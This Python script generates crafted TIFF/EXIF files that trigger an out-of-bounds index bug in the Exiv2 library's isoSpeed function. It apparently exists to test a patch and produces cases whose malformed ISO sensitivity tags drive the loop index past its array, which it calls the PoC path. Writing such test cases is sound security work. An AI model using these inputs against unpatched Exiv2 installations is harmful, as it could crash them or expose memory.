#!/usr/bin/env python3
"""Generate crafted big-endian TIFF/EXIF files that probe Exiv2::isoSpeed.

Usage: python3 isospeed_make_cases.py OUTDIR

Each file carries an Exif (Photo) IFD with a chosen SensitivityType value
(tag 0x8830) and chosen SensitivityType-referenced ISO tags
(StandardOutputSensitivity 0x8831, RecommendedExposureIndex 0x8832,
ISOSpeed 0x8833), with a chosen TIFF type so the written value either
parses as a long (parseLong ok) or not (a RATIONAL n/0, which parseLong
rejects). No legacy ISO tag (Exif.Photo.ISOSpeedRatings and the rest of
the first keys[] list) is written, so isoSpeed always enters the
SensitivityType loop. The index into sensKeys->keys[] (size sensKeys->count,
1..3) is the probed invariant: the unpatched bound idx < cnt (cnt = 36, the
size of the unrelated legacy keys[] array) lets idx run past count into the
NULL key slots and the adjacent static array.

The manifest (OUTDIR/MANIFEST.tsv) lists each case name and its spec.
A case file is named <case>.tif. The companion runner feeds each to the
exiv2 summary print (the PoC path printSummary -> printTag(isoSpeed)).
"""
import struct
import sys
from pathlib import Path

SHORT, LONG, RATIONAL = 3, 4, 5
TSIZE = {SHORT: 2, LONG: 4, RATIONAL: 8}

T_SENSTYPE = 0x8830
T_SOS = 0x8831   # StandardOutputSensitivity
T_REI = 0x8832   # RecommendedExposureIndex
T_ISOSPEED = 0x8833
T_EXIFIFD = 0x8769

# sensitivityKey[st-1]: (count, ordered tag list) in src/easyaccess.cpp
SENSKEYS = {
    1: (1, [T_SOS]),
    2: (1, [T_REI]),
    3: (1, [T_ISOSPEED]),
    4: (2, [T_REI, T_SOS]),
    5: (2, [T_ISOSPEED, T_SOS]),
    6: (2, [T_ISOSPEED, T_REI]),
    7: (3, [T_ISOSPEED, T_REI, T_SOS]),
}


def entry(tag, typ, count, value_bytes, ext):
    """Build a 12-byte IFD entry; value inline if it fits, else into ext."""
    if len(value_bytes) <= 4:
        field = value_bytes + b"\x00" * (4 - len(value_bytes))
        return struct.pack(">HHI", tag, typ, count) + field, ext
    off = ext["base"] + len(ext["buf"])
    ext["buf"] += value_bytes
    return struct.pack(">HHI", tag, typ, count) + struct.pack(">I", off), ext


def val_bytes(typ, nums):
    if typ == SHORT:
        return b"".join(struct.pack(">H", n) for n in nums)
    if typ == LONG:
        return b"".join(struct.pack(">I", n) for n in nums)
    if typ == RATIONAL:
        return b"".join(struct.pack(">II", a, b) for a, b in nums)
    raise ValueError(typ)


def build_tiff(photo_entries):
    """photo_entries: list of (tag, typ, count, nums). Returns file bytes.

    Layout: header(8) | IFD0(one Exif-pointer entry) | PhotoIFD | ext data.
    """
    header = b"MM\x00\x2a" + struct.pack(">I", 8)
    ifd0_off = 8
    ifd0_size = 2 + 12 * 1 + 4
    photo_off = ifd0_off + ifd0_size
    n = len(photo_entries)
    photo_size = 2 + 12 * n + 4
    ext = {"base": photo_off + photo_size, "buf": b""}

    photo_bytes = struct.pack(">H", n)
    for tag, typ, count, nums in photo_entries:
        vb = val_bytes(typ, nums)
        e, ext = entry(tag, typ, count, vb, ext)
        photo_bytes += e
    photo_bytes += struct.pack(">I", 0)

    ifd0 = struct.pack(">H", 1)
    ifd0 += struct.pack(">HHI", T_EXIFIFD, LONG, 1) + struct.pack(">I", photo_off)
    ifd0 += struct.pack(">I", 0)

    return header + ifd0 + photo_bytes + ext["buf"]


def good(tag):
    return (tag, LONG, 1, [100])


def zero(tag):
    # LONG 0: parses ok (ok=true) so isoSpeed breaks without the while loop
    return (tag, LONG, 1, [0])


def unparseable(tag):
    # RATIONAL n/0: write() yields "n/0", parseLong returns ok=false
    return (tag, RATIONAL, 1, [(7, 0)])


def empty(tag):
    # count 0: write() yields an empty string, parseLong ok=false
    return (tag, LONG, 0, [])


def cases():
    """Yield (name, description, photo_entries)."""
    # st range guards: st_val out of 1..7 breaks before the loop
    yield ("st0_senstype_zero", "SensitivityType=0 (st<1, break)",
           [(T_SENSTYPE, SHORT, 1, [0])])
    yield ("st8_senstype_over", "SensitivityType=8 (st>7, break)",
           [(T_SENSTYPE, SHORT, 1, [8])])
    yield ("no_senstype", "no SensitivityType tag (md_st end, break)", [])

    for st in range(1, 8):
        count, tags = SENSKEYS[st]
        base = [(T_SENSTYPE, SHORT, 1, [st])]
        # A: referenced tag absent -> findMetadatum end -> break, no while
        yield (f"st{st}_absent", f"st={st} count={count}, no ISO tag present",
               list(base))
        # B: first referenced tag present, good value -> break with md, no while
        yield (f"st{st}_good", f"st={st} count={count}, {hex(tags[0])} good value",
               base + [good(tags[0])])
        # C: first referenced tag present, unparseable -> reaches the while loop
        yield (f"st{st}_unparse", f"st={st} count={count}, {hex(tags[0])} n/0 (reaches while)",
               base + [unparseable(tags[0])])
        # D: first referenced tag present, empty value -> reaches the while loop
        yield (f"st{st}_empty", f"st={st} count={count}, {hex(tags[0])} empty (reaches while)",
               base + [empty(tags[0])])
        # E: LAST referenced tag present, unparseable (idx matches at count-1)
        if count >= 2:
            yield (f"st{st}_last_unparse",
                   f"st={st} count={count}, last tag {hex(tags[-1])} n/0 (reaches while)",
                   base + [unparseable(tags[-1])])
        # F: ALL referenced tags present but all unparseable
        if count >= 2:
            yield (f"st{st}_all_unparse",
                   f"st={st} count={count}, all tags n/0 (reaches while)",
                   base + [unparseable(t) for t in tags])


def main():
    outdir = Path(sys.argv[1])
    outdir.mkdir(parents=True, exist_ok=True)
    man = ["case\tdescription"]
    for name, desc, entries in cases():
        data = build_tiff(entries)
        (outdir / f"{name}.tif").write_bytes(data)
        man.append(f"{name}\t{desc}")
    (outdir / "MANIFEST.tsv").write_text("\n".join(man) + "\n")
    print(f"wrote {len(man) - 1} cases to {outdir}")


if __name__ == "__main__":
    main()
